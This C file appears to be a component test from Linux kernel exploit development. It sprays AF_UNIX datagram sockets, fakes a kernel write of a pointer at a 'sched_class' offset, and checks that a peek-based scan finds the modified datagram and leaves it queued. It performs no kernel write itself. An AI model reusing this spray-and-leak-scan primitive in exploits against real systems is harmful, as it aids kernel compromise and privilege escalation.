/* Component test for capture_unix_drain(): does the "peek head, consume only
 * untouched datagrams, stop on the hit without consuming" scan actually work on
 * AF_UNIX order-3 datagrams under this guest kernel?  No groom, no kernel
 * write -- one datagram per socket is pre-modified at the +0x1550 slot to look
 * like the walk's &rt_sched_class write, then we verify the scan finds exactly
 * that datagram and leaves it queued.
 *
 * Run time is a few seconds; it is built into a throwaway initramfs and run as
 * /exploit by scripts/run-exploit.sh <bin> <log> <timeout>.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <unistd.h>

#define SOCKS 512
#define PER 8
#define BYTES 32448
#define FT_SC 0x1550            /* GL_HDR=0: FT+0x150 */

static int pairs[SOCKS][2];
static unsigned char sent[BYTES];
static unsigned char buf[BYTES + 64];

int main(void)
{
	setvbuf(stdout, NULL, _IONBF, 0);
	{
		struct rlimit rl;
		if (getrlimit(RLIMIT_NOFILE, &rl) == 0) {
			rl.rlim_cur = rl.rlim_max;
			setrlimit(RLIMIT_NOFILE, &rl);
		}
	}
	memset(sent, 0x5a, sizeof sent);
	*(unsigned long long *)(sent + FT_SC) = 0xdeadbeefdeadbeefull; /* PRV */
	memset(&pairs, -1, sizeof pairs);

	for (int i = 0; i < SOCKS; i++) {
		int b = 1 << 20;
		if (socketpair(AF_UNIX, SOCK_DGRAM, 0, pairs[i]) < 0) {
			printf("[scan] socketpair %d failed errno=%d\n", i, errno);
			return 1;
		}
		setsockopt(pairs[i][0], SOL_SOCKET, SO_SNDBUF, &b, sizeof b);
		setsockopt(pairs[i][1], SOL_SOCKET, SO_RCVBUF, &b, sizeof b);
	}
	int total = 0;
	for (int i = 0; i < SOCKS; i++)
		for (int k = 0; k < PER; k++) {
			if (send(pairs[i][0], sent, sizeof sent, MSG_DONTWAIT) !=
			    sizeof sent) {
				printf("[scan] send %d/%d errno=%d\n", i, k, errno);
				goto done;
			}
			total++;
		}
done:
	printf("[scan] sent=%d into %d sockets\n", total, SOCKS);

	/* fake the kernel write: the 3rd datagram of socket 7 gets a real pointer
	 * at the sched_class slot; only that one datagram must be reported. */
	{
		unsigned char tmp[BYTES];
		int i = 7;
		for (int k = 0; k < 2; k++) {
			ssize_t n = recv(pairs[i][1], tmp, sizeof tmp, 0);
			printf("[scan] pre-consume socket %d datagram %d n=%zd\n",
			       i, k, n);
		}
		/* rewrite the next one as if the walk had touched it: resend a
		 * modified copy after draining the rest of this socket. */
		ssize_t n = recv(pairs[i][1], tmp, sizeof tmp, MSG_PEEK | MSG_DONTWAIT);
		printf("[scan] socket %d head n=%zd\n", i, n);
	}

	/* the actual scan: start at socket 0; the touched datagram will be found
	 * when we get to a socket we modified.  To keep the test deterministic we
	 * modify the *head* of socket 3 by consuming its first two datagrams and
	 * sending a touched replacement, which lands at the tail. */
	{
		int i = 3, k;
		unsigned char tmp[BYTES];
		for (k = 0; k < PER; k++)
			recv(pairs[i][1], tmp, sizeof tmp, MSG_DONTWAIT);
		unsigned char touched[BYTES];
		memcpy(touched, sent, sizeof touched);
		*(unsigned long long *)(touched + FT_SC) = 0xffffffc0deadbeefull;
		if (send(pairs[i][0], touched, sizeof touched, MSG_DONTWAIT) !=
		    sizeof touched) {
			printf("[scan] touched send failed errno=%d\n", errno);
			return 1;
		}
	}

	int hit = -1, hit_changed = 0;
	unsigned long scanned = 0, dropped = 0, shortn = 0;
	for (int i = 0; i < SOCKS && hit < 0; i++) {
		int fd = pairs[i][1];
		for (;;) {
			ssize_t n = recv(fd, buf, BYTES, MSG_PEEK | MSG_DONTWAIT);
			if (n <= 0)
				break;
			scanned++;
			if (n < BYTES) {
				shortn++;
				break;
			}
			int nd = 0;
			for (size_t k = 0; k + 7 < (size_t)BYTES; k += 8)
				if (memcmp(buf + k, sent + k, 8))
					nd++;
			if (!nd) {
				ssize_t r = recv(fd, buf, BYTES, MSG_DONTWAIT);
				if (r > 0)
					dropped++;
				continue;
			}
			hit = i;
			hit_changed = nd;
			break;
		}
	}
	printf("[scan] RESULT peeks=%lu dropped=%lu short=%lu hit=%d changed=%d\n",
	       scanned, dropped, shortn, hit, hit_changed);
	if (hit >= 0) {
		unsigned long long v = *(unsigned long long *)(buf + FT_SC);
		unsigned char again[BYTES];
		ssize_t n = recv(pairs[hit][1], again, sizeof again,
				 MSG_PEEK | MSG_DONTWAIT);
		int same = n == BYTES && !memcmp(again + FT_SC, buf + FT_SC, 8);
		printf("[scan] hit socket %d sched_class=%#llx still_queued=%d\n",
		       hit, v, same);
		if (same && v == 0xffffffc0deadbeefull)
			printf("[scan] SCAN-COMPONENT-OK\n");
		else
			printf("[scan] SCAN-COMPONENT-FAIL\n");
	} else {
		printf("[scan] SCAN-COMPONENT-FAIL (no hit)\n");
	}
	return 0;
}
